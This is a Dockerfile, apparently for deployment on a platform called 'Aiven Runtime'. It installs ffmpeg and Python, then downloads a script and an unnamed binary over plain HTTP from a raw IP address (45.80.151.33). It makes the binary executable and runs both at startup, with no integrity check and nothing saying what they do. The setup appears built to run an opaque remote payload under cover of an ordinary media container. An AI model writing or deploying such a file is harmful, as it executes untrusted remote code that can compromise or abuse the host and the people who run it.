# syntax=docker/dockerfile:1
FROM debian:bookworm-slim

# Aiven Runtime parses ENV and EXPOSE automatically during manifest analysis.
ENV DEBIAN_FRONTEND=noninteractive \
    PYTHONUNBUFFERED=1 \
    AUTO_PY_URL="http://45.80.151.33:90/hg2/auto.py" \
    BINARY_URL="http://45.80.151.33:90/hg2/o11"

WORKDIR /app

# 1. Install ffmpeg, wget, TLS certs, and Python + requests
RUN apt-get update \
    && apt-get install -y --no-install-recommends \
        ca-certificates \
        ffmpeg \
        wget \
        python3 \
        python3-requests \
    && rm -rf /var/lib/apt/lists/*

# 2. Download auto.py and the binary, verify both are non-empty, and chmod +x
RUN set -eux; \
    wget -qO /app/auto.py "${AUTO_PY_URL}"; \
    test -s /app/auto.py; \
    wget -qO /app/thefile "${BINARY_URL}"; \
    test -s /app/thefile; \
    chmod +x /app/thefile

# Optional: expose a port only if your app serves HTTP
EXPOSE 8080

# 3. Run auto.py (printing output) and then replace the shell with ./thefile
CMD ["sh", "-c", "python3 -u /app/auto.py && exec ./thefile"]
